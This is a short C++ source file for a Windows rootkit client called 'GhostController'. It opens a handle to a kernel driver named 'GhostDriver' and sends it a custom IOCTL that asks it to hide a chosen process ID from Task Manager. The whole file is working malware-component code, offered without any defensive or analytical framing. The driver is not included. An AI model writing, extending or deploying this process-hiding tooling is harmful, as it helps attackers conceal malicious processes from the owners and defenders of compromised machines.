#include <windows.h>
#include <iostream>
#include <string>

#define IOCTL_GHOST_HIDE_PROCESS CTL_CODE(FILE_DEVICE_UNKNOWN, 0x800, METHOD_BUFFERED, FILE_ANY_ACCESS)

int main(int argc, char* argv[]) {
    printf("==========================================\n");
    printf("      GhostController - Rootkit Client    \n");
    printf("==========================================\n");

    if (argc < 2) {
        printf("Usage: GhostController.exe <PID_TO_HIDE>\n");
        return 1;
    }

    DWORD pid = std::stoi(argv[1]);

    // Open handle to the driver
    HANDLE hDevice = CreateFile(L"\\\\.\\GhostDriver", GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
    if (hDevice == INVALID_HANDLE_VALUE) {
        printf("[!] Failed to open handle to GhostDriver. Is the driver loaded?\n");
        printf("[!] Error: %d\n", GetLastError());
        return 1;
    }

    printf("[+] Opened handle to GhostDriver.\n");
    printf("[*] Attempting to hide PID: %d\n", pid);

    DWORD bytesReturned;
    BOOL success = DeviceIoControl(
        hDevice,
        IOCTL_GHOST_HIDE_PROCESS,
        &pid, sizeof(pid),
        NULL, 0,
        &bytesReturned,
        NULL
    );

    if (success) {
        printf("[+] Success! Process %d should now be invisible in Task Manager.\n", pid);
    } else {
        printf("[!] Failed to send HIDDEN command. Error: %d\n", GetLastError());
    }

    CloseHandle(hDevice);
    return 0;
}
